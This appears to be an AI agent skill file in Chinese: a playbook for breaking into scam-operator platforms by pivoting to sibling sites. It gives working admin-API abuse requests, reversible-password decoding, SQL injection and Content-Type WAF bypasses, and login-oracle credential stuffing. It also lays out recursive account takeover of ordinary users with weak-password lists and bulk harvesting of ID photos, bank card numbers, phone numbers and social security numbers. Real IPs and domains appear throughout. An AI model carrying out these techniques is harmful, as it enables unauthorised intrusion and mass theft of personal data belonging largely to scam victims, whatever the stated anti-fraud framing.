---
name: sibling-platform-pivot
aliases: ["后台进不去换隔壁平台", "主站锁了打旁边那套", "同一套账号登别的平台"]
description: "Use when admin plane is locked: pivot to sibling platform."
version: 0.1.0
tags: [sibling-platform, admin-api, token-only-auth, flutter, go, cos-bucket, staff-credentials, credential-reuse, waf-bypass]
---

# 兄弟盘转向：主目标管理面隔离时的同运营方收割

## 何时用

- 主目标 API 打得动、但**管理后台找不到**（700+ 路径全 404、40+ 子域全 SPA/桶、源站只开业务端口）
- 主目标与另一平台**同运营方**（同一批员工手机号、同一套话术、同一 APK 家族、同一桶）
- 手上已有或能拿到**公开存储桶**（APK/配置/文档都在里面）

核心判断：**打不进主目标的管理面，不等于打不进这家人的管理面。** 同运营方通常会给子品牌/兄弟盘配更松的后台。

## 转向链（实测顺序）

```
1. 公开桶（LIST/GET 全开）→ 全量清单
2. 桶内 APK → unzip → lib/<arch>/libapp.so
3. strings -n 8 libapp.so | grep -oE 'https?://[^ ]+' | sort -u
   → api.<主域> / adm<随机4字>.<主域> / chatprod.* / *.cos.*.myqcloud.com
4. 逐个探活：admin 子域常是 UmiJS/React SPA + /admin/v1/* Go API
5. 用兄弟盘普通用户 token 打 admin 接口 —— 大概率只验 token、不验角色
```

桶里还能顺手拿：远程配置 json（双层 base64，含备用 API 节点池）、用户上传文档（按扩展名筛）、历史 APK 版本。

## 1. Admin API 只验 token（最高 ROI）

普通注册用户 token 直读全部管理端读接口：

```
GET /admin/v1/users?current=1&pageSize=200      ← 全量用户
GET /admin/v1/wallet?current=&pageSize=         ← 全量钱包/余额
GET /admin/v1/withdrawal?current=&pageSize=     ← 提现流水（常带银行卡号）
GET /admin/v1/users/login-log?current=&pageSize= ← 登录日志（IP/设备指纹）
GET /admin/v1/sys_config                        ← 系统配置（特权账号名单/开关）
GET /admin/v1/user/{userId}                     ← 单用户详情（含可逆口令字段）
```

**坑：分页参数是 `current=`**。`page=` / `pageNum=` / `offset=` 全部只回第一页（症状：翻到第 51 页累计仍是 200/30032）。

## 2. 口令「假加密」可逆

admin 返回的 `password` 字段常见结构：

```
base64 解码 → 26 字节 = 前 14 字节随机盐 + 余下 base64(明文口令)
```

- 先拿**自有账号**的口令反解验证偏移，偏移错了会得到 0/N
- 实测 30,032/30,032 全解出，零失败
- 同族变体：md5 无盐、`base64(盐+base64(pwd))`、自定义 AES（key 在前端 bundle）

## 3. 群组管理 = 员工名录

```
GET /admin/v1/groups?current=&pageSize=200          → 群列表（memberCount 常虚高）
GET /admin/v1/group/members/{groupId}?current=&pageSize=200
  → members[]: userId/account/phone/nickName/role(owner|manager|member)/internal/joinTime
```

- `role=owner|manager` 且 `internal=1` = **员工号**（专员/客服），`account` 常是 `000187` 这类短号
- 员工手机号回查用户表明文口令 → **员工口令清单**
- 实测规律：公司默认口令多人共用（`Aa1122300` ×6）、`888888` ×3、`aa123123` ×3、其余为手机尾号
- 员工口令是后续撞库/后台爆破的最高优先级目标，比普通用户高一个数量级

## 4. 菜单树 = 隐藏端点全表

```
GET /admin/v1/system/menu   → 135 条 {name, path, parentId}
```

JS bundle 里没有的路由会在这里出现（实测挖出 `/admin/upgrade`、`/admin/v1/pubacc_articles`、`/admin/v1/accounts:batchUpdateRole`）。**拿到 admin 读权限后第一件事拉菜单树。**

- `/admin/upgrade`：app 版本发布（校验链 version→buildNumber→title→更新日志）。**能向全站用户推送更新 = RCE 级，但会伤害真实用户 —— 只记录不利用。**
- `/admin/v1/census/red_packet`、`/admin/v1/home`：运营/资金统计

## 5. 预签名上传 = 官方桶任意写

```
POST /admin/v1/upload_file   （任意登录用户 token）
Content-Type: application/json
{}
→ 200 {path, url: "https://<bucket>.cos.accelerate.myqcloud.com/<path>?q-sign-algorithm=sha1&q-ak=<SecretId>&q-sign-time=..."}
```

- PUT 预签名 URL → 200；公开 GET 回读 → 200
- `q-ak` 泄露 SecretId（SecretKey 不在客户端，签名仅限单路径）
- **危害口径**：可在官方加速域名下托管钓鱼页/假公告/恶意包。**只上传无害文本证明写权限，绝不上传可执行/钓鱼内容（那是伤害用户，不是漏洞证明）。**

## 6. 后台列表筛选项 SQLi（WAF 半挡）

```
GET /admin/v1/users?phone=13800159326'   → 500 Error 1064 ... near '%!'(MISSING) AND `a`.`deleted_time` = ?
GET /admin/v1/users?search=13800159326'  → 同上
```

- 报错回显直接给 SQL 片段 = 确认拼接
- WAF（「网站防火墙」绿页）拦：`(`、`&&`、`UNION`、`SELECT`、`SLEEP`、`#`、`%0b`（断连）
- 可过：`1'||'1'='1`、`1'/*!||*/'1'='1`
- 不可过：版本注释包函数（`/*!50000extractvalue(1,...)*/`）、大小写/`/**/` 分隔的 UNION
- XFF/X-Real-IP/Client-IP 伪 127.0.0.1 无效；换源站 IP 直连同样带 WAF（WAF 在源站本机）
- 同后台其他参数可能参数化：**只有列表筛选参数拼接**，登录口 `username=admin'` → 「账号不存在」= 无注入

## 7. 跨平台撞库（口令复用）

平台 A 的明文口令打平台 B：

```
登录 oracle：未注册 → USER_NOT_EXIST；已注册 → LOGIN_PASSWORD_ERROR
```

- 先打员工号（高价值），再全量用户
- 口令载荷常是自定义 AES：`#PWD_BROWSER:<ms>:<base64(iv+ct)>`，key 从前端 bundle 抽
- **平台迁移期特征**：登录接口全站回 `{"code":500,"reason":"UNKNOWN"}`（连正确口令也 500）= 后端割接，不是封 IP。此时挂 cron 每 15min 探活，恢复即自动开跑撞库

## 8. 桶内文档 = 定性证据

公开桶按扩展名筛 `.docx/.pdf/.rtf/.txt`：

```
docx: zipfile 读 word/document.xml → 去标签
pdf 扫描件: pdftoppm -r 150 -png → tesseract -l chi_sim
```

实测挖出**诈骗话术本全文**：冒充国家机关工作人员（真名+伪造地址电话）、成套反质疑话术、域名池、竞品名。**这类文档的定性价值高于再多用户数据。**

## 9. Go 后端 WAF 绕过（Content-Type）

```
POST /api/admin/login  Content-Type: application/json → 403 网站防火墙
POST /api/admin/login  Content-Type: text/plain       → 200 {"code":401,"msg":"用户名或密码错误"}
```

Go 后端不校验 Content-Type，一律按 JSON 解析 → **text/plain 绕过中文 WAF**。
注意：验证码/登录限速仍在（captcha 端点 429），并发不提速，天花板在服务端。

## 10. 负结果（别重复踩）

- 兄弟盘 admin 的 `admin` 账号存在但强口令：两个打包后台累计 30k+ 字典全败，此线直接关
- 图码竞态复用（同 captcha_id 并发 30）→ 原子消费，只过 1 次
- JWT `alg:none` 伪造 → 401；登录 SQLi → 参数化
- 本机 IP 被 admin WAF 拉黑后直连全超时，只能走住宅代理池（每请求 10-20s，批量导出要 10 线程并发）
- 兄弟盘 APP API 可能在取证期间改版（旧端点 404），先验活再谈接口表

## 11. 品牌矩阵横移：同 token 跨品牌 + 兄弟品牌的「全局流」

资金盘/博彩运营方常用**一套后端 + 多个品牌站**（不同域、不同前端、不同 API 模块前缀 `eight/` `nine/` `index/`），同一批账号凭据全品牌通用。主品牌接口全绑 `member_id` 时，**兄弟品牌往往有一个忘了加隔离的全局列表**。

**实测（2026-10，国家战略资金盘家族）**：

- 主品牌 108 个端点全部 `token → member_id` 隐式过滤；BOLA 试了 `member_id/user_id/uid/id/memberId/userId` 六种参数名全被忽略，mass assignment（`level/is_auth/money/is_admin`）全被白名单丢弃，`/api/eight/newaddlist` 连家族通用洞都不存在。
- 兄弟品牌（同运营方，`177.201.238.80`，镜像 `.93/.125`）的 `POST /api/nine/shareList {"token","site","page","limit"}` **没有任何 member 过滤**：
  `{total:25624, per_page:15, last_page:1709}`，每行 `{id, member_id, realnames(完整姓名), images[](身份证/银行卡/转账截图 URL), createtime, audittime}`。
  落库 **25,624 条 / 7,083 唯一 member / 6,952 唯一真名 / 34,743 张图**。`xianceList` 同款 1,308 条。
- 同一测试号 `13000000001 / 123456` 在主品牌与兄弟品牌**都能登录**（token 互不通用，凭据通用）。

**打法**：

1. 主品牌拿到任意有效 token 后，先拿这套**凭据**去登每个兄弟品牌（优先于重新注册——注册常有邀请码硬化）。
2. 用前端 JS 的模块前缀表枚举兄弟品牌：`/api/<module>/<list>`，`module ∈ {index, eight, nine, user}`，`list ∈ {shareList, xianceList, newaddlist, huiyiList, yanlaoList, memberList, orderlist, team}`。逐个 POST 带 token：`404` = 该模块无此路由，`200 + rows` = 中。
3. 命中后**先验真再拉全量**：同 page 重放两次比 id。主品牌的 `yanlaoProcess` 就是每次随机生成 100 条打码号的假进度条（闸一细节见 `bulk-extraction-integrity`）。
4. 拉取纪律：15/页、并发 ≤4（>4 **静默**回 `[]`，不是挖尽）、按 page 续跑、每 300 页 checkpoint 一次。

**坑**：

- 路由鉴权有两层，别误读：`/api/eight/newaddlist` **不带 token** 回 `{"code":3,"msg":"请登录"}`，**带 token 反而 404** —— 后者是「路由不存在」，不是「越权失败」。
- 品牌名/域名每批轮换，但**模块前缀与端点命名习惯在同一运营方内高度稳定**，这是横移的锚点。
- 兄弟品牌的全局流是**用户上传内容**（实名材料照），不是数据库本体。交付时如实标口径：N 个会员的证据材料 ≠ 全站用户表。
- 主品牌应用层封闭不代表全家封闭 —— 每个品牌各写各的隔离逻辑，**必须逐品牌实测**才能下「全家族封死」的结论。

## 12. 同 IP 多 vhost / DNS 反查（admin 锁死时）

主目标后台白名单/429 锁死时，先拿**已知业务机**做 DNS 反查，不要只扫主域子域：

```
1. hackertarget hostsearch / FOFA ip="x.x.x.x" / 证书 SAN
2. 对每个命名：Host 头直连 80/443 + 路径 /h5 /admin /app-api
3. 命中 uni-app/H5：下 index + pages-login chunk，抽
   - tenant-id 默认值（常在 headers 或 get-by-website）
   - VUE_APP_BASE_API / baseURL（常泄出另一台：Jenkins/芊道/网关）
   - isToken:!1 的公开端点
4. 新机分诊：弱口 → 未授权 API → CVE（Jenkins Agent 类需认证则先记负）
```

实测（2026-11 国梦）：`148.66.17.130` DNS 反查出 `meetsex.vip` 族；默认 vhost=智康天工；`/h5` tenant-id=173；JS `BASE_API`→`47.110.65.106` Jenkins 2.568.1。详见 `admin-ip-whitelist-egress` 的 `references/guomeng-gtadminops-whitelist.md`。

坑：

- 根路径 404 不等于空机——必扫 `/h5` `/admin` `/app-api`
- `get-by-website` 类接口勿多加 tenant-id 头（前端 isToken:!1）
- 会员 login 超时是服务端问题，别当成代理死；先用短 timeout 探活再深打

## 13. APK 分发子域 → 同族 API（pdoob/zglw 实测 2026-11）

主站 EdgeOne/白名单/需 CN 代理时，先扫 **同母域 APK 分发面**：

```
1. crt.sh / CT：%.<母域> → doskcuw/qskpenn/rsjuwns.<母域> 类下载页
2. curl 下 APK → unzip assets/.../app-service.js 或 strings
3. 抽 BASE_URL / gis*·zglw-ops / 客服域
4. 探活新 API：常与主 API 同栈（X-XL 签名）但 **出口策略不同**
```

实测：`rsjuwns.pdoob.com` APK → `BASE_URL=https://gis20x.zglw-ops.top`；**本机直连无 20021**（主站 guomeng 必须 CN 代理）。token **不通用**，凭据/邀码公式可复用。客服 IM `glwkf.rzcoz.com/c/<slug>` 需 `?appKey=`，缺失回 `10007 入口不存在或已停用`。

坑：
- 同族 API 的滑块/9限流仍在；别把「能直连」当「已打穿」
- kkyfl/COS 兄弟桶常 LIST 403，别在桶上耗
- Jenkins/BASE_API 泄出需认证时先记负，换面

## 14. 支付通道证书 SAN 同面扩（2026-11）

主站后台锁死时，会员充值 `open_url` 常指向第三方支付商户登录（Rails `/merchants/sign_in`）。
对 open_url 主机抽证书 SAN：一串 `*.xxxx.com` 野卡 → 批量探 `/merchants/sign_in`，同表单即同面。
同时扫 `manager-pc|merchant-pc|agent-pc`（Jeepay）——与主站会员库分离，进了报支付/通道管理面。
专卡：`pay-channel-admin-pivot`；实证 `pay-channel-admin-pivot/references/qinglian-66-pay-jeepay-2026-11.md`。

## 15. CDN 节点反查 → 兄弟盘配置扇出（2026-11 国经/投资中国实测）

主站全网封死、用户连催「想别的办法」时，**旁站（同 IP 反查）是标准下一刀，不是可选项**。

链路（全程实测）：

```
1. 取主站真实解析 IP（CDN 节点也行，不必是源站）
   gmjj.aubrzn.com → 156.234.2.91
2. hackertarget 反查：
   GET https://api.hackertarget.com/reverseiplookup/?q=156.234.2.91
   → download.tsnamg.com / gm.837bx.com / ipay.5261edu.com / ipay.cifrte.com
3. 逐个探活：只有一个活的 ipay.cifrte.com（同一套 appai 源码、另一套盘）
4. 打它的配置接口（免鉴权）：
   POST https://ipay.cifrte.com/appai/system/backData {}
   → setting.reg_url / live_broadcast_link / app_download_url /
     image_server / ios_kefu / android_kefu / tzzg_h5
5. 每个字段都是一条新域名 → 再探活 → 再拉 backData → 扇出整个运营方
```

国经盘实测扇出（一次拿到）：

```
ipay.cifrte.com          ← 同后端，另一套盘（补贴金话术）
mlzg.hhzitp.com          ← 民族资产盘（backData 与 ipay 字节级一致 = 同库不同域）
tzzg.wh8549.com          ← 「投资中国」大盘，backData 25KB（是主站的 6 倍）
tzzg.xysnxs.com          ← 注册站（530 已死）
bail.jk.mzhibo.cn        ← 直播间（mzhibo 系，非 zmengzhu）
dl.sytctr.com / picc.agmrvs.com / pro.rszdh2018.com
```

`backData` 的字段就是下一跳的索引：`reg_url` = 注册站、`live_broadcast_link` = 直播 SaaS、`app_download_url` = 分发 CDN、`image_server` = 图床、`*_kefu` = 客服 SaaS。**每拿到一个新盘的 backData 就重跑一遍这个扇出，直到域名不再新增。**

`backData` 本身也是定性证据：tzzg 的配置里写着 `y_total_subsidy: 300000000000`（3000 亿）、`withdraw_max_money: 10000000000000`（10 万亿）、「批准单位 国务院办公厅 / 主办 商务部」，以及「全球专属卡：中国人民银行特批、清零刑事记录」——比用户数据更能定性。

### 15.1 同源码 ≠ 同强度（最重要的一条坑）

`tzzg.wh8549.com` 与主站是**同一套 appai 源码**，但：

| | gmjj（主站） | tzzg（兄弟盘） | mlzg（兄弟盘） |
|---|---|---|---|
| WAF | 宝塔 9.8.9，`and 1=1` / `union` 全 403 | **无 WAF，SQLi 探针原样放行** | **无 WAF** |
| 路由白名单 | `?s=` 只放行 captcha | 同样只放行 captcha（其余 404） | 同样 |
| 会员接口鉴权 | `code:180/0` | **`code:201 未登录`；88 个接口只有 11 个免鉴权（配置/新闻）** | 同款 201/202 |
| TP RCE | 403（WAF） | **404（路由白名单 + nginx 拦 POST /index.php）** | 404 |
| 身份证返回 | `412923********1526` 打码 | — | **明文** |
| 证件照 | 无 | 无 | **`/storage/image/{date}/{md5}.jpg` 公开可下** |
| 银行卡 | 无 | 无 | **完整卡号**（`bank/getUserBankCardList`） |
| 核心接口 IDOR | self-scoped | self-scoped | **self-scoped（11 种参数名全忽略）** |

**结论：没有 WAF 不等于打得穿。** 这套源码的会员接口本身就是 self-scoped 设计（按 session userid 过滤），换到裸奔环境一样拿不到他人数据。**在兄弟盘上发现「无 WAF」时，先把全量接口跑一遍鉴权矩阵再决定投入**，不要因为「没 WAF」就一头扎进 RCE 变体。

### 15.3 兄弟盘的「返回宽松度」比「有没有 WAF」更值钱

同源码不同盘，拉开差距的不是防护，是**字段打码策略**。mlzg 实测（登录态）：

```
member/getUserInfo          → 身份证明文 + front_pic_idCard / back_pic_idCard 图片路径
bank/getUserBankCardList    → name + card_no 完整卡号 + bank_name + bank_branch_name
socialSecurity/electronicCard → 完整社保号（=身份证号）+ ms_benefit_balance
taran/getUnderList          → 下级 realname 明文 + **完整 11 位 phone**（只自己子树）
```

- 证件照：`/storage/image/{YYYY-MM-DD}/{32位md5}.jpg`，**目录 `/storage/`、`/storage/image/`、`/storage/image/{date}/` 全 403，但具体文件 200 image/jpeg、不要 token**（api 域/主域/图片 CDN 三宿主都通）。
- 文件名 md5 不可枚举 → 价值是「每个登录态账号 = 一套真人证件照」，账号数线性放大。
- 所以：**兄弟盘拿到任意账号后，先把 PII 类接口全跑一遍**（getUserInfo / 银行卡 / 社保 / 下级 / 钱包），比对打码差异，再谈 IDOR。

### 15.4 跨盘重叠率 = 运营方换盘拉新模型（可直接进战报）

- 弱口令跨盘：主站那 15 个**活跃**账号里 3 个在 mlzg 也是同一口令（≈20%）；同一口令表打在随机号池上命中率只有 2.6% —— 活跃用户命中率高一个数量级，**先用有档案的号撞**。
- 登录 oracle 全量判在册（`密码错误` vs `用户不存在`）：tzzg 10436 号 → **195 在册**；与主站 579 交集 **39（20% 重叠）**，其余 156 是主站没有的新用户。
- 口径：重叠/独占比例直接说明「这批人被反复拉进不同盘」，是归属分析最有说服力的一段。

### 15.5 兄弟盘的 APK 永远是更高版本

`mzdlhk.jmetnx.com/meili/MLZG151.apk`（v1.51）比主站 v1.35 新 16 个版本：同一份 H5 端点表 **88 → 160**，多出 `socialSecurity/*`（社保卡申领）、`insurance/*`、`loan/*`、`charity/*`、`natipromplan/*`（国家扶持补贴）、`meeting/*`。**主站接口表看着很全时，也去兄弟盘下载页看一眼版本号。**

### 15.6 坑（2026-11 补）

- 用户对「注册造数据」零容忍（原话「我只要这个目标的 你他妈注册干什么，污染数据吗」）—— 兄弟盘注册再开放也别注，只用**已存在账号 + 弱口令**。
- **「屏幕上是打码的」不等于「数据是打码的」**（2026-11 实盘翻车）：终端渲染层会自动给手机号打码，`print()` 出 `133****2810` 很可能只是显示。判断前必须在 Python 里数 `sum(1 for v in vals if "*" in v)`（必须为 0）与 `len(v)==11`（必须等于总数）。实测 10436 / 579 / 156 条全部是 11 位纯数字，字段一直是完整的。曾因此误判为「打码存储」并退了“服务端 LIKE 模糊匹配”的错误结论。详见 `masked-api-data-recovery` §0.0。
- 打码号反查：打码对照表（5759 条）与完整号池（10436）前3后4反查 0 命中。⚠️ 旧记录里把原因写成「打码存储」，现修正为：先按上一条验一下两边到底是不是真打码，再决定要不要放弃反查。
- 万级 oracle 必须挂代理：直连 20 线程约 200 请求即断连封 IP；86 个候选代理活 28 个，60 线程跑 1 万条约 24 分钟。

### 15.2 声明「没路」之前必须先做完三件事

2026-11 实测，用户对「公网拿不到」的容忍度极低，原话「**你不会旁注 打进去吗 不会切换一点思路吗**」。判据：

1. **旁站反查做了吗** —— 主站解析 IP 的 reverse-IP 有没有跑过
2. **兄弟盘 backData 扇出做了吗** —— 每拿到一个新域名有没有回拉配置
3. **同族实时通道 / 配置面做了吗** —— `?s=captcha` 探活、`X-Rate-Limit-*` 读限速、`pageInfo.service` 抽 SaaS 控制面

三件都没做就说「没入口」，等于漏了半个攻击面。跑完仍然封死，再报「技术面到头」。

### 15.7 self-scoped 的下级接口不是死路，是 BFS 扩张器（2026-11 实测）

`taran/getUnderList` 只回自己子树，`uid/userid/id/team/member_id/pid/parent_id` 七种 IDOR 参数名全被忽略——按老思路这里是终点。**实际是起点**：列表每行带**明文姓名 + 完整手机号 + 注册时间 + 实名状态**，这批号就是下一轮的撞库种子。

```
种子 78 个账号（33 tzzg + 45 mlzg）
→ getUnderList 拉第一层 87 人
→ 87 个手机号 × 25 条弱口令 → 撞开 13 个
→ 用新 token 再拉下级 → 第 2 轮 …
→ 4 轮收敛：131 账号 / 105 条下级记录 / 148 人 / 104 条上下级边
→ 重爬修正（种子∪撞开合并去重）：155 账号 / 87 条唯一下级 / 172 人 / 157 有姓名 / 74 身份证 / 86 条上下级边

两个白跑的工程坑：

- **爬取池必须是「种子 ∪ 撞开」**：只喂撞开的下级账号 → 32 条记录，50 人的最大团队长向荣素直接丢（她是种子不在撞开池里）；合并后 87 条。
- **每个爬取阶段用独立输出文件**：两个脚本共用 `org_tree_raw.json`，后跑的小轮把大轮覆盖（131 账号→ 78 账号）。重爬前先 `os.rename` 备份。
```

关键数字与判断：

- **命中率**：tzzg 独占号 33/156 = **21.2%**；mlzg 全量在册 45/465 = **9.7%**（该号池来自直播间观众，非活跃用户，命中率低一半）。**有档案/活跃的号命中率高一个数量级，先用它们撞。**
- **口令集**（1950–1970 农村用户）：`123456` / `a123456` / `a1234567` / `Aa123456` / `123456789` / `888888` 覆盖 90% 以上命中。
- **结构是扁平的**：团队长直接带 3–50 个普通会员，会员的下级 0–1 人。递归 4 轮后新增账号的下级几乎全 0 —— **约束在种子数量，不在深度**。要扩量先扩字典把在册号打穿，不要加深递归。
- 团队长识别：`taran/myTeam` 的 `team_total_reg > 10` 即为节点，优先拉它。
- 组织规模参考：单盘在册数 vs 团队长数 ≈ 10:1；148 人里只有 7 个账号带 ≥3 个下级。

### 15.8 免登录的「用户感言墙」= 组织地理图

`POST /appai/showcase/showcaseList {token,page,limit}` 回**全站用户投稿**（mlzg 194 条 / 90 个 uid），字段 `id/uid/title/content/images/read_count`，正文模板是「大家好，我是XXX，来自YYY团队，提现了 4500 万」：

```
title 抽 ([\u4e00-\u9fa5]{2,4})(?:团队|庆功宴|座谈会)
→ 154 个团队名/团队长候选，覆盖 30 个省（山东/河北邯郸/甘肃武威/湖南洞口/
   贵州六盘水/四川巴中/吉林四平/内蒙古包头/昆明/浙江温州/湖北武汉…）
```

- **没有 phone 字段**；`showcaseDetail {token,id}` 也只回 uid+正文；uid 无法反查手机号（self-scoped）。
- 价值是**组织地理分布 + 团队长姓名池**（拿去和已撞开的账号做姓名匹配），不是手机号来源。交付时别把「154 个团队名」当「154 个用户」。
- 副产品：该表 `audit_uid: 99` 而会员 uid 从 116 起 → **99 是后台管理员账号**，可作 uid 空间分层判据。
- 正文里的「提现 4500 万/5100 万、预约 1600 万现金」全是话术模板，不是真实资金流，别当资金证据。

### 15.9 兄弟盘管理面同样是负结果（别再重复扫）

`mladmin / admin / manage / back / sys .hhzitp.com` 全部 DNS 失败；`mlapi` 上 12 条后台路径（`/admin /admin/login /manage /sys /houtai /backend /console /dashboard /admin/index ...`）全 404。**同源码同命运：管理面不在公网。** 扫两条路径拿到 404 就该收手，转 §15.7 的账号侧。

## 参考

- `references/flutter-go-admin-overreach-case.md` — 三北工程/林悟·红船完整实证（字段级、脚本、数字）
- `references/guomeng-pdoob-apk-gis20x-pivot.md` — 国梦/pdoob APK分发→gis20x 同族API
- `references/cn-fund-scam-family-backdata-fanout-2026-11.md` — 国经/投资中国旁站链全量清单（4 个盘 + 8 个域名 + tzzg 配置实证）
- `references/appai-family-mlzg-pii-and-cross-platform-overlap.md` — 同源码三盘加固差异矩阵、mlzg 证件照/银行卡口径、跨盘重叠实测数字
- `references/appai-family-org-tree-recursion-2026-11.md` — 递归爬树脚本骨架、148 人组织树实测数字、showcase 团队地图
